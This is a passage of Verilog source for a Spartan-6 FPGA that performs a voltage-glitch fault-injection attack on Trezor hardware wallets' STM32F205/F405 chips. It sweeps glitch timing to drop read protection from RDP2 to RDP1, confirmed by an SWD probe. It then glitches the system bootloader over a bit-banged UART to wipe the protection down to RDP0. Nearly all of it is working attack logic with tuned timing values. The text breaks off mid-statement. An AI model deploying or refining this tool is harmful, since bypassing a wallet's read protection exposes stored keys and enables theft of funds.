//-------------------------------------------------------
// creator  : Abdurrahman Nurhakim
// email    : abdurrahmannurhakim@gmail.com
// purpose  : Fault Injection for Trezor Series using Spartan 6 FPGA
// detail   : Downgrading STM32F205/STM32F405 from RDP2 into RDP0
//-------------------------------------------------------
//
// HIGH-LEVEL FLOW
// ---------------------------------------------------------------------
// Stage 1 (RDP2 -> RDP1):
//   - power_signal switches the target on
//   - a short voltage glitch (glitch_signal) is fired at a tunable
//     time offset (glitch_pos) after power-on
//   - the custom SWD bit-bang probe (sclk/swdio) then checks whether
//     the target still answers on the SWD line; a response means the
//     glitch worked and the device dropped from RDP2 to RDP1
//   - if there is no response, the target is power-cycled (power_restart)
//     and the glitch position is swept (glitch1_shift) until a hit
// ---------------------------------------------------------------------
// Stage 2 (RDP1 -> RDP0, bootloader UART attack):
//   - the target boots into the STM32 system-memory bootloader
//     (go_to_bootloader/BOOT0 is held high)
//   - a custom bit-banged UART (115200 baud, 8E1) talks to the
//     bootloader: sync 0x7F -> 0x11 (GET) -> 0xEE, waiting for the
//     ACK byte 0x79 (auto-baud measurement of PULSE_SIGNAL_RECEIVE)
//   - once the bootloader answers, a second voltage glitch is fired
//     while the memory-write command for the address table in
//     global_defs.vh (option-byte / flash regions) is sent, wiping the
//     read-protection option bytes (RDP1 -> RDP0)
// ---------------------------------------------------------------------

`timescale 1ns / 1ps
`include "global_defs.vh"

module main(
    input  wire i_Clock,           // 32 MHz board oscillator
    input  wire i_Reset,           // active-high reset
    input  wire glitch_start,      // button: start glitch / advance to the next stage
    input  wire glitch_counter,    // button: select the next memory-address entry
    input  wire swdio_in,          // SWDIO read-back (target -> FPGA)
    input  wire command_rx,        // UART RX line from the target bootloader
    output wire monitor_rx,        // UART RX monitor (pass-through of command_rx)
    output wire monitor_tx,        // UART TX monitor (pass-through of command_tx)
    output wire output_swd,        // SWD probe activity indicator
    output wire glitch_signal,     // glitch pulse output (crowbar / MOSFET driver)
    output wire power_signal,      // target power control output
    output wire go_to_bootloader,  // BOOT0 line: held high to force the system-memory bootloader
    output wire command_tx,        // UART TX line to the target bootloader
    output wire width_sig,         // test-pulse width indicator
    output wire sclk,              // SWD clock output
    inout  wire swdio,             // SWD data line (tri-state)
    output wire status_bootloader, // LED: bootloader stage active
    output wire hash_added_status  // LED: memory entry selected
);

    //-------------------------------------------------------
    // 1) PLL: 32 MHz -> 128 MHz (system clock for all logic)
    //-------------------------------------------------------
    wire pll_clk_128m;   // PLL output clock (128 MHz)
    wire pll_feedback;   // PLL feedback clock
    wire pll_locked;     // PLL lock indicator

    // PLL configuration:
    // Fpfd = Fin / DIVCLK_DIVIDE  = 32 MHz / 1  = 32 MHz  (19-500 MHz allowed)
    // Fvco = Fpfd * CLKFBOUT_MULT = 32 MHz * 20 = 640 MHz (400-1080 MHz allowed)
    // Fout = Fvco / CLKOUT0_DIVIDE = 640 MHz / 5 = 128 MHz
    PLL_ADV #(
        .BANDWIDTH("OPTIMIZED"),
        .CLKIN1_PERIOD(31.25),     // input clock period of 32 MHz = 31.25 ns
        .DIVCLK_DIVIDE(1),         // input divider: 32 MHz / 1 = 32 MHz
        .CLKFBOUT_MULT(20),        // multiplier: 32 MHz * 20 = 640 MHz (VCO)
        .CLKOUT0_DIVIDE(5),        // VCO divider: 640 MHz / 5 = 128 MHz
        .COMPENSATION("SYSTEM_SYNCHRONOUS")
    ) pll_adv_inst (
        // Input clock & reset
        .CLKIN1(i_Clock),
        .CLKFBIN(pll_feedback),
        .RST(i_Reset),
        // Output clock & feedback
        .CLKFBOUT(pll_feedback),
        .CLKOUT0(pll_clk_128m),
        .LOCKED(pll_locked),
        // Unused ports
        .CLKIN2(1'b0),
        .CLKINSEL(1'b1),
        .CLKOUT1(),
        .CLKOUT2(),
        .CLKOUT3(),
        .CLKOUT4(),
        .CLKOUT5()
    );

    //-------------------------------------------------------
    // 2) Glitch tuning values
    //    All values are counts of 128 MHz clock cycles
    //    (1 cycle = 7.8125 ns).
    //-------------------------------------------------------
    // Stage-1 glitch position, measured from power-on
    parameter BASE_POS    = 153600; // 1.2 ms after power-on
    // Fine offset added on top of BASE_POS (position scanning)
    parameter TARGET_POS  = 28005;
    // Maximum extra wait before re-arming the stage-2 glitch loop
    parameter MAX_TIME_WAIT = 3260;

    // Effective stage-1 glitch position (BASE + TARGET)
    reg [31:0] glitch_pos    = BASE_POS + TARGET_POS;
    // Measured ACK response delay of the bootloader (stage 2, auto-learned)
    reg [31:0] ack_delay_est = 0;
    // Current sweep offset of the stage-1 glitch
    reg [31:0] glitch1_shift = 0;
    // Current sweep offset of the stage-2 glitch
    reg [31:0] glitch2_shift = 0;
    // Number of repetitions already done at the current stage-1 sweep step
    reg [31:0] glitch1_shift_cnt = 0;
    // Number of repetitions already done at the current stage-2 sweep step
    reg [31:0] glitch2_shift_cnt = 0;
    // Sweep position that produced a successful stage-1 hit (debug/log)
    reg [31:0] glitch1_hit_pos = 0;

    // Stage-2 glitch base position (bootloader phase)
    reg [31:0] BASE_POS_BOOT = 1180;
    // Repetitions of each stage-1 sweep step before moving on
    reg [31:0] REPEAT_GLITCH   = 3;
    // Repetitions of each stage-2 sweep step before moving on
    reg [31:0] REPEAT_GLITCH_2 = 10;

    // Stage-1 glitch pulse width (150 ns)
    reg [31:0] GLITCH_WIDTH   = 20;
    // Stage-2 glitch pulse width (350 ns)
    reg [31:0] GLITCH_WIDTH_2 = 45;
    // Stage-1 sweep range (how many positions to try)
    reg [31:0] RANGE_GLITCH   = 911;
    // Stage-2 sweep range (how many positions to try)
    reg [31:0] RANGE_GLITCH_2 = 501;

    // When (after power-on) the SWD probe starts listening
    reg [31:0] READ_SWD_POSITION = BASE_POS + TARGET_POS + 19228 + 29901;
    // Power-off hold time between failed glitch attempts
    reg [31:0] WAIT_TIME    = 2640110;

    // UART bit-time counters @ 128 MHz (115200 baud -> 1111 cycles)
    reg [31:0] PULSE_SIGNAL         = 1111; // nominal TX bit time (8.68 us)
    reg [31:0] PULSE_SIGNAL_RECEIVE = 1111; // measured RX bit time (auto-baud)
    reg [31:0] uart_half_pulse      = 556;  // half bit time (RX start-bit sampling)
    reg [31:0] PULSE_READ           = 1111; // measured pulse width of the bootloader response

    // General timeout (button debounce, waiting loops)
    reg [31:0] TIMEOUT     = 384010110;
    // Inter-frame delay between bootloader UART commands
    reg [31:0] DELAY_TIME  = 5011010;

    //-------------------------------------------------------
    // 3) Internal registers
    //-------------------------------------------------------
    // --- Stage-1 sweep control ---
    reg [31:0] glitch1_timer    = 0; // main stage-1 timing counter
    reg [31:0] btn_start_dbnc   = 0; // debounce counter for glitch_start
    reg [31:0] poweroff_cnt     = 0; // power-off hold counter between attempts
    reg [31:0] boot_delay_cnt   = 0; // delay counter before entering bootloader mode

    reg glitch1_run          = 0; // RUN the stage-1 glitch sweep
    reg glitch1_found        = 0; // stage-1 glitch detected a live SWD response
    reg hold_shift           = 0; // freeze the sweep position (stay on the hit)
    reg iteration_done       = 0; // one sweep iteration (glitch + probe) finished
    reg power_restart        = 0; // power-cycle the target and retry
    reg stage1_done          = 0; // stage 1 completed (RDP2 -> RDP1 succeeded)
    reg glitch1_pulse        = 0; // buffered stage-1 glitch pulse
    reg target_power         = 0; // buffered target power output

    // --- SWD bit-bang probe ---
    reg swd_probe_on         = 0; // SWD probing session is active
    reg swd_ready            = 0; // SWD clock warm-up phase finished
    reg [31:0] swd_init_cnt  = 0; // SWD clock warm-up counter
    reg [31:0] swd_clk_cnt   = 0; // SWD clock / bit-position counter
    reg [31:0] swd_bit_cnt   = 0; // captured-bit index
    reg [31:0] swd_zero_cnt  = 0; // number of 0s in the captured buffer
    reg [31:0] swd_one_cnt   = 0; // number of 1s in the captured buffer
    reg swd_clk_out          = 0; // SWD clock output value
    reg swd_io_drive         = 1; // SWDIO output value (when driving)
    reg swd_read_mode        = 0; // 0 = drive SWDIO, 1 = tri-state and read
    reg swd_capture          = 0; // sample swdio_in into the buffer
    reg [0:9] swd_rx_bits;          // 10-bit SWD response buffer
    reg [0:8] uart_rx_bits;         // 9-bit UART response buffer (start bit + 8 bits)

    // --- Stage-2 / bootloader UART control ---
    reg [31:0] uart_fsm_state     = 0; // bootloader UART state machine (0..18)
    reg [31:0] uart_tx_bit        = 0; // bit index of the byte being transmitted (0..11)
    reg [31:0] uart_rx_bit        = 0; // bit index of the byte being received (0..8)
    reg [31:0] uart_tx_tick       = 0; // bit-time counter for TX
    reg [31:0] uart_rx_tick       = 0; // bit-time counter for RX
    reg [31:0] uart_ack_timeout   = 0; // timeout counter while waiting for the ACK
    reg [31:0] ack_wait_cnt       = 0; // cycles spent waiting for the bootloader ACK
    reg [8:0] ack_retries         = 0; // retry counter when no ACK is received
    reg [31:0] uart_delay_cnt     = 0; // inter-frame / wait-state delay counter
    reg [31:0] baud_measure_cnt   = 0; // measures the received bit time (auto-baud)
    reg [31:0] baud_meas_iter     = 0; // auto-baud calibration iterations (max 100)
    reg [31:0] rx_pulse_meas_cnt  = 0; // pulse-width measurement of RX data bits
    reg [31:0] status_pulse_cnt   = 0; // toggles width_sig at PULSE_READ rate
    reg [31:0] mem_index          = 0; // selected entry of the address table
    reg [31:0] glitch2_timer      = 0; // stage-2 glitch timing counter
    reg [31:0] poweroff_cycle_cnt = 0; // power-off recovery step counter
    reg [31:0] btn_hash_dbnc      = 0; // debounce counter for glitch_counter

    reg uart_tx_line       = 0; // UART TX line value
    reg uart_byte_sent     = 0; // the current UART byte has been fully sent
    reg uart_read_done     = 0; // the bootloader RX frame has been fully captured
    reg wait_ack           = 0; // waiting for the first ACK (sync phase)
    reg uart_synced        = 0; // baudrate calibrated and UART synchronized
    reg parse_ack          = 0; // a full RX frame is ready to be validated
    reg bootloader_request = 0; // request to enter the bootloader stage
    reg bootloader_led     = 0; // LED: bootloader stage active
    reg suppress_glitch    = 0; // suppress the stage-2 glitch (busy receiving)
    reg glitch2_success    = 0; // stage-2 glitch succeeded (ACK captured)
    reg glitch2_run        = 0; // run the stage-2 glitch sweep loop
    reg glitch2_fire       = 0; // one-shot trigger to fire a stage-2 glitch
    reg glitch2_found      = 0; // stage-2 glitch position found (debug/log)
    reg stage2_confirmed   = 0; // user confirmed to start stage 2
    reg baud_measure_on    = 0; // user confirmed to run the baudrate measurement
    reg process_done       = 0; // whole process finished
    reg width_toggle       = 0; // buffered width_sig output
    reg mem_sel_pressed    = 0; // memory-entry select button pressed
    reg glitch2_pulse      = 0; // buffered stage-2 glitch pulse

    // --- Loop / misc ---
    reg [31:0] bit_idx     = 0; // generic loop index

    //-------------------------------------------------------
    // 4) Main state machine (clocked by the PLL output)
    //    WARNING: do not reorder the statements below - the
    //    non-blocking "last assignment wins" semantics depend on it.
    //-------------------------------------------------------
    always @(posedge pll_clk_128m or posedge i_Reset) begin
        if (i_Reset) begin
            // Reset every counter, flag and output
            `INIT_ADDRESS_TABLE;
            glitch1_timer     <= 0;
            btn_start_dbnc    <= 0;
            poweroff_cnt      <= 0;
            swd_init_cnt      <= 0;
            swd_clk_cnt       <= 0;
            glitch2_shift     <= 0;
            btn_hash_dbnc     <= 0;
            process_done      <= 0;
            wait_ack          <= 0;
            uart_synced       <= 0;
            poweroff_cycle_cnt <= 0;
            glitch2_shift_cnt <= 0;
            ack_wait_cnt      <= 0;
            mem_sel_pressed   <= 0;
            stage2_confirmed  <= 0;
            baud_measure_on   <= 0;
            baud_measure_cnt  <= 0;
            status_pulse_cnt  <= 0;
            glitch1_hit_pos   <= 0;
            uart_ack_timeout  <= 0;
            uart_tx_tick      <= 0;
            uart_rx_tick      <= 0;
            glitch1_run       <= 0;
            glitch1_found     <= 0;
            hold_shift        <= 0;
            iteration_done    <= 0;
            power_restart     <= 0;
            bootloader_request <= 0;
            uart_byte_sent    <= 0;
            uart_rx_bits      <= 9'b0;
            glitch2_found     <= 0;
            parse_ack         <= 0;
            glitch2_timer     <= 0;
            uart_tx_bit       <= 0;
            uart_rx_bit       <= 0;
            uart_delay_cnt    <= 0;
            boot_delay_cnt    <= 0;
            target_power      <= 0;
            glitch1_pulse     <= 0;
            glitch1_shift     <= 0;
            glitch1_shift_cnt <= 0;
            swd_probe_on      <= 0;
            swd_clk_out       <= 0;
            swd_io_drive      <= 1;
            swd_ready         <= 0;
            swd_rx_bits       <= 10'b0;
            swd_bit_cnt       <= 0;
            swd_zero_cnt      <= 0;
            swd_one_cnt       <= 0;
            stage1_done       <= 0;
            glitch2_run       <= 0;
            uart_fsm_state    <= 0;
            glitch2_fire      <= 0;
            ack_retries       <= 0;
            uart_tx_line      <= 1;
            mem_index         <= 0;
            uart_read_done    <= 0;
            width_toggle      <= 0;
            suppress_glitch   <= 0;
            glitch2_success   <= 0;
            baud_meas_iter    <= 0;
            rx_pulse_meas_cnt <= 0;
        end else begin

            // ------------------------------------------------------------
            // Button handling (debounced with TIMEOUT/2)
            // ------------------------------------------------------------
            if (glitch_start) begin
                if (btn_start_dbnc == (TIMEOUT/2)) begin
                    btn_start_dbnc <= 0;
                    mem_sel_pressed <= 0;
                    if (stage1_done == 0) begin
                        // First press: start the stage-1 sweep
                        glitch1_run <= 1;
                    end else if (stage1_done == 1 && stage2_confirmed == 0) begin
                        // Second press: confirm stage 2 (bootloader UART attack)
                        stage2_confirmed <= 1;
                    end else if (glitch2_run == 1 && baud_measure_on == 0) begin
                        // Third press: enable the auto-baud measurement
                        baud_measure_on <= 1;
                    end else if (glitch2_success == 1) begin
                        // Reset the success flag so the attack can be redone
                        glitch2_success <= 0;
                        bootloader_led <= 0;
                    end

                    // Wrap the UART state machine after the last command
                    if (uart_fsm_state >= 18) begin
                        uart_fsm_state <= 1;
                        bootloader_led <= 0;
                    end
                end else begin
                    btn_start_dbnc <= btn_start_dbnc + 1;
                end
            end else if (glitch_counter) begin
                if (btn_hash_dbnc == (TIMEOUT/2)) begin
                    btn_hash_dbnc <= 0;
                    if (uart_fsm_state >= 18) begin
                        // Reset the memory index after the last entry
                        glitch2_found <= 0;
                        mem_sel_pressed <= 0;
                    end else if (mem_sel_pressed == 0 && glitch2_success == 1) begin
                        // Select the next address-table entry
                        mem_sel_pressed <= 1;
                        if (mem_index >= 8) begin
                            mem_index <= 0;
                        end else begin
                            mem_index <= mem_index + 1;
                        end
                    end
                end else begin
                    btn_hash_dbnc <= btn_hash_dbnc + 1;
                end
            end

            // ------------------------------------------------------------
            // SWD response detector (checks for a live target after glitch)
            // ------------------------------------------------------------
            if (swd_probe_on) begin
                // Initial clock warm-up
                if (swd_ready == 0) begin
                    if (swd_init_cnt >= 10) begin
                        swd_ready <= 1;
                        swd_init_cnt <= 0;
                    end else begin
                        swd_clk_out <= 1;
                        swd_init_cnt <= swd_init_cnt + 1;
                    end
                end else if (swd_ready == 1 && swd_init_cnt >= 10) begin
                    // Toggle the SWD clock every 10 cycles
                    swd_clk_out   <= ~swd_clk_out;
                    swd_clk_cnt   <= swd_clk_cnt + 1;
                    swd_init_cnt  <= 0;
                    // Sample SWDIO when in capture mode
                    if (swd_capture == 1) begin
                        swd_rx_bits[swd_bit_cnt] <= swdio_in;
                        swd_bit_cnt <= swd_bit_cnt + 1;
                    end else begin
                        swd_rx_bits <= 10'b0;
                        swd_bit_cnt <= 0;
                    end
                end else begin
                    swd_init_cnt <= swd_init_cnt + 1;
                end

                // --- SWDIO / SCLK sequence generated from swd_clk_cnt ---
                if (swd_clk_cnt == 106 || swd_clk_cnt == 107) begin
                    swd_clk_out <= 1;
                end else if (swd_clk_cnt == 108) begin // first data bit starts here
                    swd_clk_out  <= 0;
                    swd_io_drive <= 0;
                end else if (swd_clk_cnt == 110) begin
                    swd_io_drive <= 1;
                end else if (swd_clk_cnt == 118) begin
                    swd_io_drive <= 0;
                end else if (swd_clk_cnt == 122) begin
                    swd_io_drive <= 1;
                end else if (swd_clk_cnt == 130) begin
                    swd_io_drive <= 0;
                end else if (swd_clk_cnt == 134) begin
                    swd_io_drive <= 1;
                end else if (swd_clk_cnt == 250) begin
                    swd_io_drive <= 0;
                end else if (swd_clk_cnt >= 253 && swd_clk_cnt <= 258) begin
                    swd_clk_out <= 1;
                end else if (swd_clk_cnt == 259) begin
                    swd_clk_out  <= 0;
                    swd_io_drive <= 1;
                end else if (swd_clk_cnt == 261) begin
                    swd_io_drive <= 0;
                end else if (swd_clk_cnt == 263) begin
                    swd_io_drive <= 1;
                end else if (swd_clk_cnt == 265) begin
                    swd_io_drive <= 0;
                end else if (swd_clk_cnt == 269) begin
                    swd_io_drive <= 1;
                end else if (swd_clk_cnt == 271) begin
                    swd_io_drive <= 0;
                end else if (swd_clk_cnt == 273) begin
                    swd_io_drive <= 1;
                end else if (swd_clk_cnt == 275) begin
                    swd_clk_out <= 1;
                end else if (swd_clk_cnt == 276) begin
                    swd_read_mode <= 1; // switch to input mode to read the target
                    swd_capture   <= 1; // start capturing SWDIO
                end else if (swd_clk_cnt >= 400) begin
                    swd_read_mode  <= 0; // back to output mode after the capture
                    swd_capture    <= 0; // stop capturing
                    iteration_done <= 1;
                end

                // Validate the captured 10-bit response
                if (swd_bit_cnt >= 10 && swd_capture == 1) begin
                    for (bit_idx = 0; bit_idx < 10; bit_idx = bit_idx + 1) begin
                        if (swd_rx_bits[bit_idx] == 1'b0)
                            swd_zero_cnt <= swd_zero_cnt + 1;
                        else if (swd_rx_bits[bit_idx] == 1'b1)
                            swd_one_cnt <= swd_one_cnt + 1;
                    end

                    // A response containing both 0s and 1s is considered
                    // a live target (glitch worked, RDP2 -> RDP1)
                    if (swd_zero_cnt >= 2 && swd_one_cnt >= 2) begin
                        swd_bit_cnt     <= 0;
                        glitch1_found   <= 1;
                        glitch1_hit_pos <= glitch1_shift;
                        swd_zero_cnt    <= 0;
                        swd_one_cnt     <= 0;
                    end
                end else if (swd_capture == 0) begin
                    swd_bit_cnt  <= 0;
                    swd_zero_cnt <= 0;
                    swd_one_cnt  <= 0;
                end
                // --- end of SWD sequence ---
            end else begin
                swd_clk_out   <= 0;
                swd_io_drive  <= 1;
                swd_init_cnt  <= 0;
                swd_ready     <= 0;
                swd_clk_cnt   <= 0;
                swd_read_mode <= 0; // back to output mode
                swd_capture   <= 0; // stop capturing
            end

            // ------------------------------------------------------------
            // Stage-1 glitch process (RDP2 -> RDP1)
            // ------------------------------------------------------------
            if (glitch1_run == 1 && stage1_done == 0) begin
                // Sweep position advance / reset after each failed iteration
                if (iteration_done == 1) begin
                    if (glitch1_shift >= RANGE_GLITCH) begin
                        glitch1_shift <= 0;
                        glitch1_shift_cnt <= 0;
                    end else begin
                        if (hold_shift == 0) begin
                            if (glitch1_shift_cnt >= REPEAT_GLITCH) begin
                                glitch1_shift_cnt <= 0;
                                glitch1_shift <= glitch1_shift + 1;
                            end else begin
                                glitch1_shift_cnt <= glitch1_shift_cnt + 1;
                            end
                        end
                    end
                end

                // Main glitch / power / probe sequencing
                if (glitch1_found == 1) begin
                    // Glitch hit: wait, then switch over to the bootloader
                    bootloader_request <= 1;
                    if (boot_delay_cnt >= (TIMEOUT)) begin
                        glitch1_timer  <= 0;
                        target_power   <= 1;
                        boot_delay_cnt <= 0;
                        glitch1_pulse  <= 0;
                        mem_sel_pressed <= 0;
                        glitch1_shift  <= 0;
                        glitch1_shift_cnt <= 0;
                        wait_ack       <= 0;
                        uart_synced    <= 0;
                        baud_measure_cnt <= 0;
                        hold_shift     <= 0;
                        stage1_done    <= 1;
                        glitch1_run    <= 0; // reset so stage 2 can start
                        uart_tx_line   <= 1;
                        glitch1_found  <= 0;
                        rx_pulse_meas_cnt <= 0;
                        glitch2_run    <= 1;
                        status_pulse_cnt <= 0;
                        uart_tx_tick   <= 0;
                        uart_rx_tick   <= 0;
                        uart_tx_bit    <= 0;
                        uart_rx_bit    <= 0;
                        uart_byte_sent <= 0;
                        parse_ack      <= 0;
                        uart_rx_bits   <= 9'b0;
                        uart_delay_cnt <= 0;
                        glitch2_pulse  <= 0;
                        uart_read_done <= 0;
                        uart_ack_timeout <= 0;
                        ack_wait_cnt   <= 0;
                        btn_hash_dbnc  <= 0;
                        glitch2_shift_cnt <= 0;
                        poweroff_cycle_cnt <= 0;
                        ack_retries    <= 0;
                        uart_fsm_state <= 0;
                    end else begin
                        boot_delay_cnt <= boot_delay_cnt + 1;
                    end
                end else if (power_restart == 1) begin
                    // Failed attempt: power off the target, then retry
                    if (poweroff_cnt >= WAIT_TIME) begin
                        glitch1_timer  <= 0;
                        target_power   <= 1;
                        glitch1_pulse  <= 0;
                        power_restart  <= 0;
                        poweroff_cnt   <= 0;
                    end else begin
                        poweroff_cnt   <= poweroff_cnt + 1;
                        target_power   <= 0;
                        glitch1_pulse  <= 0;
                    end
                end else begin
                    // Normal sweep: count and fire the glitch at glitch_pos
                    glitch1_timer <= glitch1_timer + 1;
                    if (glitch1_timer == (glitch_pos + glitch1_shift)) begin
                        glitch1_pulse <= 1;
                        target_power  <= 1;
                    end else if (glitch1_timer == (glitch_pos + glitch1_shift + GLITCH_WIDTH)) begin
                        glitch1_pulse <= 0;
                        target_power  <= 1;
                    end else if (glitch1_timer == READ_SWD_POSITION) begin
                        swd_probe_on  <= 1;
                        glitch1_pulse <= 0;
                        target_power  <= 1;
                    end else if (iteration_done == 1) begin
                        power_restart <= 1;
                        target_power  <= 0;
                        glitch1_pulse <= 0;
                        swd_probe_on  <= 0;
                        iteration_done <= 0;
                    end
                end
            end else if (glitch1_run == 0 && stage1_done == 0) begin
                // Idle: keep all stage-1 outputs in a safe state
                swd_probe_on  <= 0;
                glitch1_timer <= 0;
                target_power  <= 0;
                glitch1_pulse <= 0;
                glitch1_shift <= 0;
                glitch1_shift_cnt <= 0;
                iteration_done <= 0;
                swd_probe_on  <= 0;
                swd_read_mode <= 0;
                swd_capture   <= 0;
                hold_shift    <= 0;
                swd_rx_bits   <= 10'b0;
            end

            // ------------------------------------------------------------
            // Stage-2 glitch process (RDP1 -> RDP0, bootloader UART attack)
            // ------------------------------------------------------------
            if (glitch2_run == 1 && stage2_confirmed == 1 && process_done == 0) begin
                // UART bit-time clock for TX
                if (uart_tx_tick >= ((uart_synced == 1) ? PULSE_SIGNAL_RECEIVE : PULSE_SIGNAL)) begin
                    if (uart_tx_bit >= 11) begin
                        uart_tx_bit <= 0;
                    end else begin
                        uart_tx_bit <= uart_tx_bit + 1;
                    end
                    uart_tx_tick <= 0;
                end else begin
                    uart_tx_tick <= uart_tx_tick + 1;
                end

                // ACK timeout handling: no response -> retry or power-cycle
                if (uart_byte_sent == 1) begin
                    ack_wait_cnt <= ack_wait_cnt + 1;

                    if (uart_ack_timeout >= TIMEOUT) begin
                        uart_ack_timeout <= 0;
                        ack_wait_cnt <= 0;
                        if (ack_retries == 2) begin // target crashed before bootloader: restart stage 1
                            if (poweroff_cycle_cnt >= 1) begin
                                glitch2_run     <= 0;
                                bootloader_led  <= 0;
                                bootloader_request <= 0;
                                uart_byte_sent  <= 0;
                                wait_ack        <= 0;
                                uart_synced     <= 0;
                                glitch1_run     <= 1;
                                uart_half_pulse <= PULSE_SIGNAL / 2;
                                stage1_done     <= 0;
                                ack_retries     <= 0;
                                suppress_glitch <= 0;
                                glitch2_pulse   <= 0;
                                glitch1_pulse   <= 0;
                                uart_fsm_state  <= 0;
                                poweroff_cycle_cnt <= 0;
                            end else begin
                                poweroff_cycle_cnt <= poweroff_cycle_cnt + 1;
                                target_power <= 0;
                            end
                        end else begin
                            ack_retries    <= ack_retries + 1;
                            uart_byte_sent <= 0;
                            uart_tx_tick   <= 0;
                            uart_tx_bit    <= 0;
                            if (uart_fsm_state == 4) begin
                                uart_fsm_state <= 1;
                            end
                        end
                    end else begin
                        uart_ack_timeout <= uart_ack_timeout + 1;
                    end
                end else begin
                    uart_ack_timeout <= 0;
                end

                // Bootloader UART transmitter (state machine 0..18)
                if (uart_byte_sent == 0 && uart_fsm_state == 0) begin
                    // send 0x7F for command sync (LSB first: 0 11111110 -> 0x7F)
                    if (uart_tx_bit == 1) begin // start bit
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit > 1 && uart_tx_bit <= 8) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 9) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 10) begin // even parity
                        uart_tx_line <= 0 ^ 1 ^ 1 ^ 1 ^ 1 ^ 1 ^ 1 ^ 1;
                    end else if (uart_tx_bit == 11) begin // stop bit
                        uart_tx_line <= 1;
                        uart_byte_sent <= 1;
                        uart_rx_bits   <= 9'b0;
                        wait_ack       <= 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 1) begin // wait one cycle
                    // after reading/retrying, an extra delay is required
                    uart_tx_tick <= 0;
                    if (uart_delay_cnt >= ((uart_read_done == 1) ? (DELAY_TIME*25) : DELAY_TIME)) begin
                        uart_delay_cnt <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                        uart_read_done <= 0; // reset status
                        uart_tx_bit    <= 0;
                        uart_tx_tick   <= 0;
                    end else begin
                        uart_delay_cnt <= uart_delay_cnt + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 2) begin // send 0x11 (GET)
                    if (uart_tx_bit == 1) begin // start bit
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 2) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 3) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 4) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 5) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 6) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 7) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 8) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 9) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 10) begin // even parity
                        uart_tx_line <= 1 ^ 0 ^ 0 ^ 0 ^ 1 ^ 0 ^ 0 ^ 0;
                    end else if (uart_tx_bit == 11) begin // stop bit
                        uart_tx_line <= 1;
                        uart_tx_bit   <= 0;
                        uart_fsm_state <= uart_fsm_state + 1; // next command
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 3) begin // wait one cycle
                    if (uart_delay_cnt >= DELAY_TIME) begin
                        uart_tx_bit   <= 0;
                        uart_delay_cnt <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                        uart_tx_tick  <= 0;
                    end else begin
                        uart_tx_bit   <= 0;
                        uart_delay_cnt <= uart_delay_cnt + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 4) begin // send complement 0xEE
                    if (uart_tx_bit == 1) begin // start bit
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 2) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 3) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 4) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 5) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 6) begin
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 7) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 8) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 9) begin
                        uart_tx_line <= 1;
                    end else if (uart_tx_bit == 10) begin // even parity
                        uart_tx_line <= 0 ^ 1 ^ 1 ^ 1 ^ 0 ^ 1 ^ 1 ^ 1;
                    end else if (uart_tx_bit == 11) begin // stop bit
                        uart_tx_line <= 1;
                        uart_byte_sent <= 1; // now read the data
                        uart_rx_bits   <= 9'b0;
                        glitch2_fire   <= 1;
                        suppress_glitch <= 0;
                        uart_tx_bit    <= 0;
                    end
                end else if (glitch2_success == 1) begin
                    // Bootloader accepted the command: keep the target in
                    // bootloader mode and toggle the test-width indicator
                    bootloader_led <= 1;
                    uart_byte_sent <= 0;
                    uart_ack_timeout <= 0;
                    uart_fsm_state <= 5;

                    if (status_pulse_cnt == PULSE_READ) begin
                        status_pulse_cnt <= 0;
                        width_toggle <= ~width_toggle;
                    end else begin
                        status_pulse_cnt <= status_pulse_cnt + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 5) begin // wait one cycle
                    uart_ack_timeout <= 0;
                    if (uart_delay_cnt >= DELAY_TIME) begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= 0;
                        uart_fsm_state <= uart_fsm_state + 1;
                        uart_tx_tick   <= 0;
                    end else begin
                        uart_tx_bit    <= 0;
                        uart_delay_cnt <= uart_delay_cnt + 1;
                    end
                end else if (uart_byte_sent == 0 && uart_fsm_state == 6) begin // send address byte 0
                    // address_table entry -> address byte 0 of the selected memory location
                    if (uart_tx_bit == 1) begin // start bit
                        uart_tx_line <= 0;
                    end else if (uart_tx_bit == 2) begin
                        uart_tx_line <= address_table[mem_index][0][0];
                    end else if (uart_tx_bit == 3) begin
                        uart_tx_line <= address_table[mem_index][0][1];
                    end else if (uart_tx_bit == 4) begin
                        uart_tx_line <= address_table[mem_index][0][2];
                    end else if (uart_tx_bit == 5) begin
                        uart_tx_line <= address_table[mem_index][0][3];
                    end else if (uart_tx_bit == 6) begin
                        uart_tx_line <= address_table[mem_index][0][4];
                    end else if (uart_tx_bit == 7) begin
                        uart_tx_line <= address_table[mem_index][0][5];
                    end else if (uart_tx_bit == 8) begin
                        uart_tx_line <= address_table[mem_index][0][6];
                    end else if (uart_tx_bit == 9) begin
                        uart_tx_line <= address_table[mem_index][0][7];
                    end else if (uart_tx_bit == 10) begin // even parity
                        uart_tx_line <= address_table[mem_index][0][0] ^ address_table[mem_index][0][1] ^ address_table[mem_index][0][2] ^ address_table[mem_index][0][3] ^ address_table[mem_index][0][4] ^ address_table[mem_index][0][5] ^ address_table[mem_index][0][6] ^ address_table[mem_index][0][7];
